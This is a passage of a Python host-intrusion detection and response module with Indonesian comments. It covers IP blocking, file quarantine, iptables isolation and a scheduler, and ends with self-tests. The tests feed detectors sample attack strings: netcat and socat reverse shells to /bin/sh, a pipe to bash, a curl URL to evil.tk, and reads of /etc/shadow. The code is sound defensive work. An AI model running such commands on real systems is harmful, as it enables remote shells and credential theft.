        d["ips"].add(ip)
        try:
            save_denylist(d)
        except OSError as e:
            result += f" (gagal simpan denylist: {e})"
    db.log_action(actor, "block_ip", ip, result)
    return result


def unblock_ip(ip, actor="web"):
    if not _valid_ip(ip):
        result = "IP tidak valid"
    elif not lc.have("iptables"):
        result = "iptables tidak tersedia"
    else:
        result = "ok" if _iptables_rc("-D", _BLOCK_CHAIN, "-s", ip,
                                      "-j", "DROP") == 0 else "rule tidak ditemukan"
        if result == "ok":
            d = load_denylist()
            d["ips"].discard(ip)
            try:
                save_denylist(d)
            except OSError as e:
                result += f" (gagal simpan denylist: {e})"
    db.log_action(actor, "unblock_ip", ip, result)
    return result


# ========== Karantina file ==========
def quarantine_file(path, actor="web"):
    """Pindah file ke NW_QUARANTINE_DIR, chmod 000, catat hash (bisa direstore)."""
    if not isinstance(path, str) or not os.path.isabs(path) or os.path.islink(path):
        return "path tidak valid"
    qdir = os.path.realpath(db.QUARANTINE_DIR)
    real = os.path.realpath(path)
    if real == qdir or real.startswith(qdir + os.sep):
        return "path di dalam karantina"
    try:
        st = os.lstat(path)
        if not stat.S_ISREG(st.st_mode):
            return "bukan file biasa"
        with open(path, "rb") as f:
            sha = hashlib.sha256(f.read()).hexdigest()
        os.makedirs(qdir, mode=0o700, exist_ok=True)
        dest = os.path.join(qdir, f"{sha[:12]}_{os.path.basename(path)}")
        n = 1
        while os.path.exists(dest):
            dest = os.path.join(qdir, f"{sha[:12]}_{os.path.basename(path)}.{n}")
            n += 1
        shutil.move(path, dest)
        os.chmod(dest, 0o000)
    except OSError as e:
        return f"gagal karantina: {e}"
    db.quarantine_add(path, dest, sha, stat.S_IMODE(st.st_mode))
    db.log_action(actor, "quarantine", path, f"ok -> {dest}")
    return "ok"


def restore_quarantine(qid, actor="web"):
    """Kembalikan file dari karantina (hash harus sama, tujuan belum terisi)."""
    rec = db.quarantine_get(qid)
    if not rec:
        return "id tidak ditemukan"
    try:
        os.chmod(rec["q_path"], 0o600)          # 000 tak bisa dibaca bahkan owner
        with open(rec["q_path"], "rb") as f:
            sha = hashlib.sha256(f.read()).hexdigest()
        if sha != rec["sha256"]:
            return "hash berubah (ditolak)"
        if os.path.exists(rec["orig_path"]):
            return "tujuan sudah ada"
        os.makedirs(os.path.dirname(rec["orig_path"]) or "/", exist_ok=True)
        shutil.move(rec["q_path"], rec["orig_path"])
        os.chmod(rec["orig_path"], rec["mode"] or 0o644)
    except OSError as e:
        return f"gagal restore: {e}"
    db.quarantine_mark_restored(qid)
    db.quarantine_mark_restored(qid)
    db.log_action(actor, "restore", rec["orig_path"], "ok")
    return "ok"


# ========== Network isolation (panic) ==========
# ========== Network isolation (panic) ==========
_ISO_CHAIN = "NW_ISO"


def _mgmt_networks():
    """IP/CIDR yang diperbolehkan saat isolate: env + allowlist."""
    nets = []
    for raw in (db.MGMT_IPS, db.setting("mgmt_ips", "")):
        for item in (raw or "").split(","):
            item = item.strip()
            if not item:
                continue
            try:
                nets.append(ipaddress.ip_network(item, strict=False))
            except ValueError:
                continue
    for ip in rules.load_allowlist()["ips"]:
        try:
            nets.append(ipaddress.ip_network(ip, strict=False))
        except ValueError:
            continue
    seen, out = set(), []
    for n in nets:
        if n not in seen:
            seen.add(n)
            out.append(n)
    return out


def isolate(actor="web"):
    """Isolasi jaringan: drop semua masuk kecuali loopback + management/allowlist."""
    if not lc.have("iptables"):
        return "iptables tidak tersedia"
    _iptables_rc("-N", _ISO_CHAIN)
    _iptables_rc("-F", _ISO_CHAIN)
    _iptables_rc("-A", _ISO_CHAIN, "-i", "lo", "-j", "ACCEPT")
    _iptables_rc("-A", _ISO_CHAIN, "-m", "conntrack", "--ctstate",
                 "ESTABLISHED,RELATED", "-j", "ACCEPT")
    for net in _mgmt_networks():
        _iptables_rc("-A", _ISO_CHAIN, "-s", str(net), "-j", "ACCEPT")
    _iptables_rc("-A", _ISO_CHAIN, "-j", "DROP")
    if _iptables_rc("-C", "INPUT", "-j", _ISO_CHAIN) != 0:
        _iptables_rc("-I", "INPUT", "1", "-j", _ISO_CHAIN)
    db.log_action(actor, "isolate", _ISO_CHAIN, "ok")
    return "ok"


def unisolate(actor="web"):
    if not lc.have("iptables"):
        return "iptables tidak tersedia"
    _iptables_rc("-D", "INPUT", "-j", _ISO_CHAIN)
    _iptables_rc("-F", _ISO_CHAIN)
    db.log_action(actor, "unisolate", _ISO_CHAIN, "ok")
    return "ok"


def dispatch(action, payload):
    """Titik masuk /api/action. Hanya izinkan action yang dikenal."""
    a = action
    if a == "kill":
        return {"result": terminate_proc(payload.get("pid"),
                                         payload.get("name", "?"),
                                         tree=payload.get("tree", True))}
    if a == "block":
        return {"result": block_ip(payload.get("ip"))}
    if a == "unblock":
        return {"result": unblock_ip(payload.get("ip"))}
    if a == "quarantine":
        return {"result": quarantine_file(payload.get("path"))}
    if a == "restore":
        return {"result": restore_quarantine(payload.get("id"))}
    if a == "isolate":
        return {"result": isolate()}
    if a == "unisolate":
        return {"result": unisolate()}
    if a == "rollback":
        return {"result": db.fim_rollback(payload.get("path"))}
    return {"result": f"action tidak dikenal: {a}"}


# ========== Event stream (audit.log) ==========
_AUDIT_LOG = "/var/log/audit/audit.log"
_stream_on = False


def _stream_execve(stop_evt):
    """Tail audit.log dan ingest execve real-time (mengganti poll ausearch)."""
    proc = subprocess.Popen(["tail", "-n", "0", "-F", _AUDIT_LOG],
                            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                            text=True)
    buf, last = [], time.monotonic()
    try:
        for line in proc.stdout:
            buf.append(line.rstrip("\n"))
            if buf and time.monotonic() - last >= 1.0:
                fresh = db.ingest_exec_events(lc._parse_execve(buf))
                check_execve_suspicious(fresh)
                buf, last = [], time.monotonic()
            if stop_evt.is_set():
                break
    except Exception as e:
        db.log_action("scheduler", "exec_stream", _AUDIT_LOG, f"berhenti: {e}")
    finally:
        proc.terminate()


def start_stream():
    """Aktifkan ingest execve event-driven bila audit.log bisa dibaca."""
    global _stream_on
    if _stream_on or db.setting("stream", os.environ.get("NW_STREAM", "1")) == "0":
        return False
    if not lc.have("tail") or not os.access(_AUDIT_LOG, os.R_OK):
        return False
    _stream_on = True
    threading.Thread(target=_stream_execve, args=(threading.Event(),),
                     daemon=True).start()
    return True


# ========== Scheduler ==========
_sched_on = False


def tick():
    db.snapshot()           # rule ringan (network, ssh, failed_services)
    check_file_access()
    if _audit_available() and not _stream_on:
        fresh = db.ingest_exec_events(lc.exec_events("recent"))
        check_execve_suspicious(fresh)
    check_reverse_shell()
    check_file_integrity()
    check_portscan()
    check_sudo_burst()
    check_conn_spike()
    check_external_rules()
    check_suspicious_command()
    check_suspicious_url()
    check_ioc_connection()
    check_credential_access()
    check_persistence()
    check_rootcheck()
    check_anomaly()
    react_new_alerts()
    notify_new_alerts()


def _loop():
    while True:
        try:
            tick()
        except Exception:
            pass
        time.sleep(max(5, db.setting_int("sched_seconds", db.SCHED_SECONDS)))


def start():
    global _sched_on
    if _sched_on or os.environ.get("NW_SCHEDULER", "1") == "0":
        return
    _sched_on = True
    reload_denylist()          # iptables runtime hilang saat reboot
    threading.Thread(target=_loop, daemon=True).start()
    start_stream()


def run_forever():
    """Mode daemon (NW_ROLE=collector): jalankan loop di thread utama."""
    start()
    _loop()


if __name__ == "__main__":
    assert _dga_like("a1b2c3d4e5f6g7h8.top"), "DGA panjang+digit harus kena"
    assert not _dga_like("www.google.com"), "domain normal tidak boleh kena"
    assert _CMD_PATTERNS[0][0].search("echo x | bash"), "pipe ke shell"
    assert _CMD_PATTERNS[2][0].search("nc -e /bin/sh 1.2.3.4 4444"), "netcat -e"
    assert not _CMD_PATTERNS[0][0].search("ls -la"), "command biasa"
    raw = _URL_RE.findall("curl http://user:pw@evil.tk:8080/a")[0]
    assert raw.split("@")[-1].split(":")[0] == "evil.tk", "ekstraksi host"
    assert _valid_ip("203.0.113.9") and not _valid_ip("evil.tk")
    print("[ok] monitor.py heuristik command/url valid")

    # allowlist `ips` meredam alert network (ioc_connection) — cek dua arah
    import tempfile
    d = tempfile.mkdtemp()
    db.DB_PATH = os.path.join(d, "t.db")
    rules.DEFAULT_IOC = os.path.join(d, "iocs.json")
    rules.DEFAULT_ALLOW = os.path.join(d, "allowlist.json")
    with open(rules.DEFAULT_IOC, "w") as f:
        json.dump({"ips": ["203.0.113.9"]}, f)
    with open(rules.DEFAULT_ALLOW, "w") as f:
        json.dump({"ips": ["203.0.113.9"]}, f)
    rules._ioc_cache = rules._allow_cache = (None, None)
    db.init()
    db._execute("INSERT INTO network_events(ts,kind,proto,state,local,peer,proc,pid) "
                "VALUES(?,?,?,?,?,?,?,?)",
                (db._now(), "conn", "tcp", "ESTAB", "10.0.0.1:5000",
                 "203.0.113.9:443", "curl", 7))
    check_ioc_connection()
    assert db._execute("SELECT COUNT(*) FROM alerts")[0][0] == 0, \
        "IP di allowlist tidak boleh memicu ioc_connection"
    with open(rules.DEFAULT_ALLOW, "w") as f:
        json.dump({}, f)
    rules._allow_cache = (None, None)
    check_ioc_connection()
    assert db._execute("SELECT COUNT(*) FROM alerts")[0][0] == 1, \
        "tanpa allowlist IP itu harus memicu alert"
    print("[ok] monitor.py allowlist ips meredam alert network")

    # P0: deny-list persisten — validasi ketat saat simpan
    _DENYLIST_FILE = os.path.join(d, "denylist.json")
    save_denylist({"ips": ["203.0.113.9", "bukan-ip"],
                   "procs": ["evil"], "paths": ["/etc/a", "rel/path"]})
    dl = load_denylist()
    assert dl == {"ips": {"203.0.113.9"}, "procs": {"evil"},
                  "paths": {"/etc/a"}}, dl
    print("[ok] monitor.py denylist valid")

    # P0: karantina + restore roundtrip (tanpa menyentuh file sistem)
    db.QUARANTINE_DIR = os.path.join(d, "quarantine")
    fpath = os.path.join(d, "payload.sh")
    with open(fpath, "w") as fh:
        fh.write("x")
    assert quarantine_file(fpath) == "ok"
    q = db.quarantine_list()[0]
    assert not os.path.exists(fpath), "file harus pindah"
    assert os.stat(q["q_path"]).st_mode & 0o777 == 0, "harus chmod 000"
    assert quarantine_file("rel/path") == "path tidak valid"
    assert restore_quarantine(q["id"]) == "ok", restore_quarantine(q["id"])
    with open(fpath) as fh:
        assert fh.read() == "x"
    assert db.quarantine_list() == []
    print("[ok] monitor.py quarantine/restore valid")

    # P0: auto-response playbook — guard aktif + allowlist
    calls = []
    _orig_block = block_ip
    globals()["block_ip"] = lambda ip, actor="web": calls.append((ip, actor)) or "ok"
    db.set_setting("allow_actions", "1")
    db.set_setting("auto_response", "1")
    db._execute("INSERT INTO alerts(ts,severity,rule,message,detail) VALUES(?,?,?,?,?)",
                (db._now(), "high", "ssh_bruteforce", "brute",
                 "dari IP: 203.0.113.9"))
    react_new_alerts()
    assert ("203.0.113.9", "auto") in calls, calls
    globals()["block_ip"] = _orig_block
    db.set_setting("auto_response", "")   # default off lagi (fail-safe)
    db.set_setting("allow_actions", "")
    print("[ok] monitor.py playbook guard valid")

    # P0: network isolation — susunan rule iptables (dipalsukan)
    ipt_calls = []
    globals()["_iptables_rc"] = lambda *a: ipt_calls.append(a) or 0
    lc.have = lambda c: True
    db.MGMT_IPS = "10.0.0.0/8"
    assert isolate() == "ok"
    assert ("-A", "NW_ISO", "-j", "DROP") in ipt_calls
    assert ("-A", "NW_ISO", "-s", "10.0.0.0/8", "-j", "ACCEPT") in ipt_calls
    assert ("-C", "INPUT", "-j", "NW_ISO") in ipt_calls   # sudah terpasang -> tanpa -I
    ipt_calls.clear()
    assert unisolate() == "ok"
    assert ("-D", "INPUT", "-j", "NW_ISO") in ipt_calls
    print("[ok] monitor.py isolation valid")

    # P1: LOLBin — pola baru (socat exec, awk system) harus kena
    assert any(rx.search("socat tcp:203.0.113.9:1 exec:/bin/sh") for rx, _, _ in _CMD_PATTERNS)
    assert any(rx.search("awk 'BEGIN{system(\"id\")}'") for rx, _, _ in _CMD_PATTERNS)
    print("[ok] monitor.py LOLBin patterns valid")

    # P1: persistence — baseline senyap, lalu titik autostart baru memicu alert
    for k in ("persist_inv", "suid_base", "mod_base", "cred_seq"):
        db._execute("DELETE FROM meta WHERE key=?", (k,))
    db._execute("DELETE FROM alerts")
    check_persistence({"systemd": {"/etc/systemd/system/sshd.service"},
                       "cron": set(), "users": {"root"}})
    assert db._execute("SELECT COUNT(*) FROM alerts")[0][0] == 0, "baseline harus senyap"
    check_persistence({"systemd": {"/etc/systemd/system/sshd.service",
                                   "/etc/systemd/system/backdoor.service"},
                       "cron": set(), "users": {"root", "evil"}})
    assert "persistence" in {r[0] for r in db._execute("SELECT rule FROM alerts")}
    print("[ok] monitor.py persistence (baseline + delta) valid")

    # P1: rootcheck — SUID baru, modul kernel baru, NIC promisc
    db._execute("DELETE FROM alerts")
    check_rootcheck(suid={"/usr/bin/sudo:0o4755"}, modules={"ext4"}, promisc=[])
    assert db._execute("SELECT COUNT(*) FROM alerts")[0][0] == 0, "baseline rootcheck senyap"
    check_rootcheck(suid={"/usr/bin/sudo:0o4755", "/tmp/x:0o4755"},
                    modules={"ext4", "rootkit"}, promisc=["eth0"])
    hit = {r[0] for r in db._execute("SELECT rule FROM alerts")}
    assert {"suid_change", "kernel_module", "promisc_nic"} <= hit, hit
    print("[ok] monitor.py rootcheck (suid/module/promisc) valid")

    # P1: credential access — event baru (seq) => detail auid->proc->file
    db._execute("DELETE FROM alerts")
    db._execute("DELETE FROM meta WHERE key='cred_seq'")
    base = ['type=SYSCALL msg=audit(1.1:9): auid=4294967295 uid=0 pid=43 comm="cron" exe="/usr/sbin/cron" key="nw_cred"',
            'type=PATH msg=audit(1.1:9): item=0 name="/etc/shadow" nametype=NORMAL']
    check_credential_access(lines=base)
    assert db._execute("SELECT COUNT(*) FROM alerts")[0][0] == 0, "baseline cred senyap"
    check_credential_access(lines=base + [
        'type=SYSCALL msg=audit(1.1:10): auid=1000 uid=0 pid=42 comm="cat" exe="/usr/bin/cat" key="nw_cred"',
        'type=PATH msg=audit(1.1:10): item=0 name="/etc/shadow" nametype=NORMAL',
    ])
    rows = db._execute("SELECT message,detail FROM alerts WHERE rule='credential_access'")
    assert len(rows) == 1, rows
    assert rows[0][0].startswith("1 akses"), rows[0][0]        # 1 event, bukan 2 record
    assert "auid=1000" in rows[0][1] and "/etc/shadow" in rows[0][1], rows[0][1]
    print("[ok] monitor.py credential_access (auid->proc->file) valid")

    # P1: anomaly — web server men-spawn shell
    db._execute("DELETE FROM alerts")
    check_anomaly(events=[
        {"pid": 10, "ppid": 1, "comm": "nginx", "exe": "/usr/sbin/nginx", "argv": "nginx"},
        {"pid": 11, "ppid": 10, "comm": "bash", "exe": "/bin/bash", "argv": "bash -i"},
    ])
    assert "suspicious_parent" in {r[0] for r in db._execute("SELECT rule FROM alerts")}
    print("[ok] monitor.py anomaly (parent-child) valid")

    # P1: ransomware — perubahan file massal dalam satu pass FIM
    db._execute("DELETE FROM alerts")
    db.RANSOM_THRESHOLD = 3
    check_file_integrity(changes=[("modified", f"/etc/f{i}", "a" * 64) for i in range(5)])
    hit = {r[0] for r in db._execute("SELECT rule FROM alerts")}
    assert {"file_integrity", "ransomware_burst"} <= hit, hit
    print("[ok] monitor.py ransomware burst valid")
